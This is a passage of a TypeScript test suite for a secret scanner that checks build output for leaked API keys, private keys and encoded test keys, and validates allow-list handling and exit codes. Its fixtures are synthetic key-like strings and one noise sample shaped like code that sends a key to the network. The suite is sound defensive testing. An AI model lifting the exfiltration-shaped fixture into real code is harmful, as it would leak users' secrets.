    const result = await scanDirectory(await build({ 'blob.xyz': Buffer.from([0, 1, 2, 3]), 'notes.xyz': 'plain words' }));
    expect(result.counts).toMatchObject({ text: 1, binary: 1 });
  });

  it('does not run the structural rules on binary data that merely looks like code', async () => {
    const noise = Buffer.from('fetch(location.hash) sk-' + alnum(30) + ' ?clavis=1', 'latin1');
    const result = await scanDirectory(await build({ 'fonts/odd.woff2': noise }));
    expect(result.findings).toEqual([]);
  });

  it('finds a PEM private key inside a binary file', async () => {
    const pem = Buffer.from(`${join('-----BEGIN ', 'PRIVATE KEY-----')}\n${alnum(64)}\n`);
    const result = await scanDirectory(await build({ 'data/blob.bin': Buffer.concat([Buffer.from([0, 0, 0]), pem]) }));
    expect(result.findings.map((f) => f.rule)).toEqual(['private-key']);
  });

  it('never follows symbolic links', async () => {
    const outside = await build({ 'secret.txt': 'sk-' + alnum(40) });
    const root = await build({ 'a.js': 'var a=1;' });
    await symlink(path.join(outside, 'secret.txt'), path.join(root, 'link.txt'));
    const result = await scanDirectory(root);
    expect(result.findings).toEqual([]);
    expect(result.skipped).toEqual([{ file: 'link.txt', reason: 'symbolic link (never followed)' }]);
  });
});

describe('allow-list', () => {
  it('suppresses exactly the fingerprinted finding and says so', async () => {
    const leak = { 'a.js': `const k="${join('sk', '-', alnum(40))}";`, 'b.js': `const k="${join('sk', '-', alnum(40, 99))}";` };
    const root = await build(leak);
    const first = await scanDirectory(root);
    expect(first.findings).toHaveLength(2);
    const target = first.findings[0];
    const allow = parseAllowlist(`${target?.rule ?? ''} ${target?.fingerprint ?? ''}  # documentation sample, owner qa, 2026-11-17\n`);
    const second = await scanDirectory(root, { allow });
    expect(second.findings).toHaveLength(1);
    expect(second.allowed).toHaveLength(1);
    expect(second.allowed[0]?.fingerprint).toBe(target?.fingerprint);
  });

  it.each([
    ['an entry without a reason', 'provider-key 0123456789abcdef\n'],
    ['an entry with an empty reason', 'provider-key 0123456789abcdef   #   \n'],
    ['an unknown rule', 'no-such-rule 0123456789abcdef  # reason\n'],
    ['a malformed fingerprint', 'provider-key xyz  # reason\n'],
    ['extra fields', 'provider-key 0123456789abcdef extra  # reason\n'],
  ])('rejects %s', (_name, text) => {
    expect(() => parseAllowlist(text)).toThrow(/allow-list line 1/);
  });

  it('accepts comments and blank lines', () => {
    expect(parseAllowlist('# header\n\nprovider-key 0123456789abcdef  # sample key in docs, qa, 2026-11-17\n')).toEqual(new Set(['provider-key 0123456789abcdef']));
  });

  it('every rule documented in RULES can be allow-listed', () => {
    for (const rule of Object.keys(RULES)) expect(() => parseAllowlist(`${rule} 0123456789abcdef  # r\n`)).not.toThrow();
  });

  it('is applied through the command line, and a broken allow-list is a usage error (exit 2)', async () => {
    const root = await build({ 'a.js': `const k="${join('sk', '-', alnum(40))}";` });
    const err: string[] = [];
    expect(await run([root, '--allow', await emptyAllowlist()], {}, { out: () => undefined, err: (l) => err.push(l) })).toBe(1);
    const fingerprint = /fingerprint ([0-9a-f]{16})/.exec(err.join('\n'))?.[1] ?? '';
    const ok = await emptyAllowlist(`provider-key ${fingerprint}  # sample, qa, 2026-11-17\n`);
    expect(await run([root, '--allow', ok], {}, { out: () => undefined, err: () => undefined })).toBe(0);
    const broken = await emptyAllowlist('provider-key nope\n');
    expect(await run([root, '--allow', broken], {}, { out: () => undefined, err: () => undefined })).toBe(2);
  });
});

describe('command line', () => {
  it('exits 2 for a missing directory, an empty directory and a missing argument', async () => {
    const io = { out: () => undefined, err: () => undefined };
    expect(await run([path.join(tmpdir(), 'aedes-scan-does-not-exist')], {}, io)).toBe(2);
    expect(await run([await build({})], {}, io)).toBe(2);
    expect(await run([], {}, io)).toBe(2);
  });

  it('works as a real process: exit 1 on a leak, exit 0 when clean, no secret on any stream', async () => {
    const key = `testkey-${alnum(20)}`;
    const leaking = await build({ 'a.js': `var k="${key}";` });
    const clean = await build(CLEAN_FILES);
    const allow = await emptyAllowlist();
    const bad = spawnSync(process.execPath, [script, leaking, '--allow', allow], { encoding: 'utf8', env: { ...process.env, AEDES_SCAN_TEST_KEYS: key } });
    expect(bad.status).toBe(1);
    expect(bad.stdout + bad.stderr).not.toContain(key);
    expect(bad.stderr).toContain('[test-key]');
    const good = spawnSync(process.execPath, [script, clean, '--allow', allow], { encoding: 'utf8' });
    expect(good.status).toBe(0);
    expect(good.stdout).toContain('0 finding(s)');
  });

  it('prints machine-readable output with --json', async () => {
    const out: string[] = [];
    await run([await build(CLEAN_FILES), '--json', '--allow', await emptyAllowlist()], {}, { out: (l) => out.push(l), err: () => undefined });
    expect(JSON.parse(out.join('\n'))).toMatchObject({ findings: [], counts: { files: 6 } });
  });
});

describe('test keys in other encodings', () => {
  const key = `testkey-${alnum(21)}`;

  it('keyForms lists the plain, hex and base64 forms of a key without duplicates', () => {
    const forms = keyForms(key, 0);
    expect(forms.map((f) => f.label)).toEqual(expect.arrayContaining(['plain', 'hex', 'base64']));
    expect(new Set(forms.map((f) => f.text)).size).toBe(forms.length);
  });

  const encodings: [name: string, encode: (k: string) => string][] = [
    ['hex', (k) => Buffer.from(k).toString('hex')],
    ['upper-case hex', (k) => Buffer.from(k).toString('hex').toUpperCase()],
    ['base64', (k) => Buffer.from(k).toString('base64')],
    ['base64url', (k) => Buffer.from(k).toString('base64url')],
    ['base64 after one byte', (k) => Buffer.from(`a${k}`).toString('base64')],
    ['base64 after two bytes', (k) => Buffer.from(`ab${k}`).toString('base64')],
    ['base64 between other data', (k) => Buffer.from(`user:${k}:tail!`).toString('base64')],
    ['base64url between other data', (k) => Buffer.from(`ab${k}c`).toString('base64url')],
  ];

  it.each(encodings)('finds a key encoded as %s, in a text file and in a binary file', async (_name, encode) => {
    const text = `var x="${encode(key)}";`;
    const result = await scanDirectory(await build({ 'a.js': text, 'data/blob.bin': Buffer.concat([Buffer.from([0, 1, 2]), Buffer.from(encode(key))]) }), { keys: [key] });
    expect(result.findings.filter((f) => f.rule === 'test-key').map((f) => f.file).sort()).toEqual(['a.js', 'data/blob.bin']);
    expect(JSON.stringify(result)).not.toContain(key);
  });

  it('does not report an unrelated string', async () => {
    const result = await scanDirectory(await build({ 'a.js': `var x="${Buffer.from(`other-${alnum(21, 3)}`).toString('base64')}";` }), { keys: [key] });
    expect(result.findings).toEqual([]);
  });
});

describe('encrypted PEM blocks', () => {
  const body = alnum(64, 8);
  it.each([
    ['PKCS#8 encrypted', `${join('-----BEGIN ENCRYPTED ', 'PRIVATE KEY-----')}\n${body}\n`],
    ['legacy Proc-Type / DEK-Info', `${join('-----BEGIN RSA ', 'PRIVATE KEY-----')}\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,0123456789ABCDEF0123456789ABCDEF\n\n${body}\n`],
    ['legacy headers inside a JS string', `var k="${join('-----BEGIN RSA ', 'PRIVATE KEY-----')}\\nProc-Type: 4,ENCRYPTED\\nDEK-Info: AES-128-CBC,0123456789ABCDEF0123456789ABCDEF\\n\\n${body}\\n";`],
    ['OpenSSH', `${join('-----BEGIN OPENSSH ', 'PRIVATE KEY-----')}\n${body}\n`],
  ])('flags %s', async (_name, content) => {
    const text = await scanDirectory(await build({ 'a.js': content }));
    const binary = await scanDirectory(await build({ 'b.bin': Buffer.concat([Buffer.from([0, 0]), Buffer.from(content)]) }));
    expect(text.findings.map((f) => f.rule)).toContain('private-key');
    expect(binary.findings.map((f) => f.rule)).toContain('private-key');
  });
});

describe('allow-list review fixes', () => {
  const leakText = () => `const k="${join('sk', '-', alnum(40, 5))}";`;

  it('a stale entry (one that suppresses nothing) fails the scan with exit status 1', async () => {
    const root = await build(CLEAN_FILES);
    const stale = await emptyAllowlist('provider-key 0123456789abcdef  # sample key that is gone, qa, 2026-11-17\n');
    const err: string[] = [];
    expect(await run([root, '--allow', stale], {}, { out: () => undefined, err: (l) => err.push(l) })).toBe(1);
    expect(err.join('\n')).toContain('suppresses nothing');
    const result = await scanDirectory(root, { allow: new Set(['provider-key 0123456789abcdef']) });
    expect(result.unusedAllow).toEqual(['provider-key 0123456789abcdef']);
  });

  it('the fingerprint depends on the file: the same text in another file needs its own entry', async () => {
    const text = leakText();
    const result = await scanDirectory(await build({ 'a.js': text, 'b.js': text }));
    const [first, second] = result.findings;
    expect(first?.fingerprint).not.toBe(second?.fingerprint);
  });

  it('survives a rebuild that only changes the content hash of the file name', async () => {
    const text = leakText();
    const first = await scanDirectory(await build({ 'assets/app-ABCDEFGH.js': text }));
    const entry = `${first.findings[0]?.rule ?? ''} ${first.findings[0]?.fingerprint ?? ''}`;
    const second = await scanDirectory(await build({ 'assets/app-ZZ99ZZ99.js': text }), { allow: new Set([entry]) });
    expect(second.findings).toEqual([]);
    expect(second.unusedAllow).toEqual([]);
    expect(normalizeAssetName('assets/app-ABCDEFGH.js')).toBe('assets/app-[hash].js');
    expect(normalizeAssetName('assets/app-ABCDEFGH.js.map')).toBe('assets/app-[hash].js.map');
    expect(normalizeAssetName('assets/vendor.js')).toBe('assets/vendor.js');
  });
});

describe('nested compression', () => {
  it('peels x.js.gz.br and scans the content', async () => {
    const key = `testkey-${alnum(16)}`;
    const nested = brotliCompressSync(gzipSync(Buffer.from(`var k="${key}";`)));
    const result = await scanDirectory(await build({ 'a.js.gz.br': nested }), { keys: [key] });
    expect(result.findings.map((f) => [f.rule, f.file])).toEqual([['test-key', 'a.js.gz.br']]);
  });

  it('refuses what stays compressed after four layers and what is not compressed at the declared layer', async () => {
    let data = Buffer.from('var a=1;');
    for (let i = 0; i < 5; i += 1) data = gzipSync(data);
    const result = await scanDirectory(await build({ 'deep.js.gz.gz.gz.gz.gz': data, 'liar.js.gz.br': brotliCompressSync(Buffer.from('plain text, not gzip')) }));
    expect(result.findings.map((f) => [f.rule, f.file])).toEqual([
      ['precompressed-unreadable', 'deep.js.gz.gz.gz.gz.gz'],
      ['precompressed-unreadable', 'liar.js.gz.br'],
    ]);
  });
});
